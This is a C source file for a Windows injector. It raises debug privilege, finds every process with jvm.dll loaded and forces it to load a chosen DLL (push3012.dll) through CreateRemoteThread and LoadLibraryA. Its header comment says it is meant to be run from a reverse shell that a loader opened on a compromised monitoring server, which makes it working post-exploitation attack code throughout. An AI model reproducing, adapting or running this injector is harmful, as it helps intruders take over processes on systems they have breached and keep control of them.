/*
 * inject.c -- tiny LoadLibrary injector.
 *
 * Finds every 32-bit java.exe that has jvm.dll loaded and injects the given
 * DLL into it with CreateRemoteThread(LoadLibraryA).  Run it from the reverse
 * shell that the loader opened on the monitoring server:
 *
 *   inject.exe push3012.dll
 *
 * The DLL (push3012.dll) then reads push3012.ini from its own directory.
 *
 * Build (32-bit):
 *   i686-w64-mingw32-gcc -O2 -o win/inject.exe src/inject.c
 */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <string.h>

static int enable_debug(void) {
    HANDLE tok;
    TOKEN_PRIVILEGES tp;
    LUID luid;
    int ok = 0;
    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
        return 0;
    if (LookupPrivilegeValueA(NULL, "SeDebugPrivilege", &luid)) {
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ok = AdjustTokenPrivileges(tok, FALSE, &tp, sizeof(tp), NULL, NULL)
             && GetLastError() == ERROR_SUCCESS;
    }
    CloseHandle(tok);
    return ok;
}

static int has_jvm(DWORD pid) {
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPMODULE | TH32CS_SNAPMODULE32, pid);
    MODULEENTRY32 me;
    int found = 0;
    if (snap == INVALID_HANDLE_VALUE) return 0;
    memset(&me, 0, sizeof(me));
    me.dwSize = sizeof(me);
    if (Module32First(snap, &me)) {
        do {
            if (!lstrcmpiA(me.szModule, "jvm.dll")) { found = 1; break; }
        } while (Module32Next(snap, &me));
    }
    CloseHandle(snap);
    return found;
}

static int bitness_matches(HANDLE proc) {
    BOOL wow = FALSE;
    if (!IsWow64Process(proc, &wow)) return 1;   /* old OS: assume match */
#ifdef _WIN64
    return !wow;        /* 64-bit injector -> 64-bit target */
#else
    return wow;         /* 32-bit injector -> WOW64 target (32-bit JVM) */
#endif
}

static int inject_one(DWORD pid, const char *dll) {
    HANDLE proc;
    SIZE_T len = strlen(dll) + 1;
    LPVOID remote;
    HMODULE k32;
    FARPROC load;
    HANDLE th;
    DWORD rc = 0;

    proc = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
                       PROCESS_VM_OPERATION | PROCESS_VM_WRITE, FALSE, pid);
    if (!proc) {
        printf("[!] pid %lu OpenProcess failed: %lu\n", (unsigned long)pid, GetLastError());
        return 0;
    }
    if (!bitness_matches(proc)) {
        printf("[!] pid %lu bitness mismatch, skip\n", (unsigned long)pid);
        CloseHandle(proc);
        return 0;
    }
    remote = VirtualAllocEx(proc, NULL, len, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!remote) {
        printf("[!] pid %lu VirtualAllocEx failed: %lu\n", (unsigned long)pid, GetLastError());
        CloseHandle(proc);
        return 0;
    }
    if (!WriteProcessMemory(proc, remote, dll, len, NULL)) {
        printf("[!] pid %lu WriteProcessMemory failed: %lu\n", (unsigned long)pid, GetLastError());
        VirtualFreeEx(proc, remote, 0, MEM_RELEASE);
        CloseHandle(proc);
        return 0;
    }
    k32 = GetModuleHandleA("kernel32.dll");
    load = GetProcAddress(k32, "LoadLibraryA");
    th = CreateRemoteThread(proc, NULL, 0, (LPTHREAD_START_ROUTINE)load, remote, 0, NULL);
    if (!th) {
        printf("[!] pid %lu CreateRemoteThread failed: %lu\n", (unsigned long)pid, GetLastError());
        VirtualFreeEx(proc, remote, 0, MEM_RELEASE);
        CloseHandle(proc);
        return 0;
    }
    WaitForSingleObject(th, 60000);
    GetExitCodeThread(th, &rc);
    CloseHandle(th);
    VirtualFreeEx(proc, remote, 0, MEM_RELEASE);
    CloseHandle(proc);
    if (rc) {
        printf("[+] pid %lu injected, module base=0x%lx\n", (unsigned long)pid,
               (unsigned long)rc);
        return 1;
    }
    printf("[!] pid %lu LoadLibrary returned 0 (path/bitness?)\n", (unsigned long)pid);
    return 0;
}

int main(int argc, char **argv) {
    const char *dll = (argc > 1) ? argv[1] : "push3012.dll";
    char full[MAX_PATH];
    HANDLE snap;
    PROCESSENTRY32 pe;
    int n = 0, ok = 0;

    if (!GetFullPathNameA(dll, MAX_PATH, full, NULL)) strcpy(full, dll);
#ifdef _WIN64
    printf("[*] injector 64-bit -> %s\n", full);
#else
    printf("[*] injector 32-bit -> %s\n", full);
#endif

    enable_debug();
    snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) {
        printf("[!] snapshot failed: %lu\n", GetLastError());
        return 1;
    }
    memset(&pe, 0, sizeof(pe));
    pe.dwSize = sizeof(pe);
    if (Process32First(snap, &pe)) {
        do {
            DWORD pid = pe.th32ProcessID;
            if (pid <= 4) continue;
            /* The product runs its server with the bundled javaw.exe (no
             * java.exe at all), so match on "has jvm.dll" instead of the
             * image name.  This also filters out the other bitness: a
             * 32-bit injector cannot enumerate 64-bit modules and vice versa. */
            if (!has_jvm(pid)) continue;
            n++;
            printf("[*] jvm process: pid %lu %s\n", (unsigned long)pid, pe.szExeFile);
            ok += inject_one(pid, full);
        } while (Process32Next(snap, &pe));
    }
    CloseHandle(snap);
    if (!n) printf("[!] no process with jvm.dll found\n");
    printf("[*] done: %d jvm process(es), %d injected\n", n, ok);
    return ok ? 0 : 1;
}
